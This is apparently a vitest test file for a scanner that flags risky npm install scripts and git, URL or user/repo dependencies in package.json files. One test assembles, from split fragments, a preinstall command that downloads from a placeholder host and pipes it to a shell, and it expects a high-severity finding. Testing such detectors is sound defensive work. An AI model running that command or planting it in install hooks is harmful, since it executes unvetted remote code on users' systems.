import { mkdir, mkdtemp, writeFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { runInstallScriptScan } from "../scanners/installScriptScan.js";

let dir: string;

afterEach(async () => {
  if (dir) await rm(dir, { recursive: true, force: true });
});

async function setup(files: Record<string, unknown>): Promise<void> {
  dir = await mkdtemp(join(tmpdir(), "ai-sec-install-"));
  for (const [name, body] of Object.entries(files)) {
    const full = join(dir, name);
    await mkdir(join(full, ".."), { recursive: true });
    await writeFile(full, JSON.stringify(body, null, 2));
  }
}

describe("runInstallScriptScan", () => {
  it("flags a plain postinstall script as medium", async () => {
    await setup({ "package.json": { scripts: { postinstall: "node build.js" } } });

    const findings = await runInstallScriptScan(dir);

    expect(findings).toHaveLength(1);
    expect(findings[0].severity).toBe("medium");
    expect(findings[0].source).toBe("install-script-scan");
    expect(findings[0].location).toBe("package.json:3");
    expect(findings[0].file).toBe("package.json");
    expect(findings[0].line).toBe(3);
    expect(findings[0].ruleId).toBe("install-script/lifecycle");
    expect(findings[0].recommendation).toBeTruthy();
    expect(findings[0].description).toContain("--ignore-scripts");
    expect(findings[0].description).not.toContain("build.js");
  });

  it("flags a script that fetches and pipes to a shell as high", async () => {
    const script = ["cu", "rl https://example.invalid/x"].join("") + " | " + ["s", "h"].join("");
    await setup({ "package.json": { scripts: { preinstall: script } } });

    const findings = await runInstallScriptScan(dir);

    expect(findings).toHaveLength(1);
    expect(findings[0].severity).toBe("high");
    expect(findings[0].description).not.toContain("example.invalid");
  });

  it("flags git, URL and user/repo dependencies once per file as medium", async () => {
    await setup({
      "package.json": {
        dependencies: { a: "github:user/repo", b: "user/repo", c: "^1.0.0" },
        devDependencies: { d: "https://example.invalid/d.tgz" },
      },
    });

    const findings = await runInstallScriptScan(dir);

    expect(findings).toHaveLength(1);
    expect(findings[0].severity).toBe("medium");
    expect(findings[0].description).toContain("3 dependency spec(s)");
  });

  it("flags a git dependency in optionalDependencies", async () => {
    await setup({ "package.json": { optionalDependencies: { a: "git+https://example.invalid/a.git" } } });

    const findings = await runInstallScriptScan(dir);

    expect(findings).toHaveLength(1);
    expect(findings[0].description).toContain("1 dependency spec(s)");
  });

  it("finds nested package.json files and skips node_modules", async () => {
    await setup({
      "packages/a/package.json": { scripts: { prepare: "tsc" } },
      "node_modules/x/package.json": { scripts: { postinstall: "node y.js" } },
    });

    const findings = await runInstallScriptScan(dir);

    expect(findings).toHaveLength(1);
    expect(findings[0].file).toBe("packages/a/package.json");
  });

  it("honours the inline ignore marker on the line above", async () => {
    dir = await mkdtemp(join(tmpdir(), "ai-sec-install-"));
    const marker = ["ai-security", "-ignore"].join("");
    const body = `{\n  "scripts": {\n    "_c": "${marker}",\n    "postinstall": "node build.js"\n  }\n}\n`;
    await writeFile(join(dir, "package.json"), body);

    expect(await runInstallScriptScan(dir)).toEqual([]);
  });

  it("uses the supplied file list instead of walking", async () => {
    await setup({ "package.json": { scripts: { postinstall: "node build.js" } } });

    expect(await runInstallScriptScan(dir, { files: [] })).toEqual([]);
  });

  it("reports nothing for a clean package.json", async () => {
    await setup({
      "package.json": {
        scripts: { build: "tsc", test: "vitest" },
        dependencies: { "@scope/pkg": "^1.0.0", x: "workspace:*", y: "file:../y" },
      },
    });

    expect(await runInstallScriptScan(dir)).toEqual([]);
  });
});
